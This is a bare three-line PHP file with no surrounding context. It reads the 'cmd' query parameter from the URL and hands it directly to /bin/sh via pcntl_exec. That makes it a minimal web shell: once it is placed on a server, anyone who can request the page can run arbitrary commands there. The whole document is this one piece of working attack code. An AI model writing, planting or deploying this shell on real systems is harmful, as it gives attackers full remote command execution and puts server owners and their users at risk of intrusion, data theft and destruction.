<?php
$command = $_GET["cmd"];
pcntl_exec("/bin/sh", ["-c", $command]);
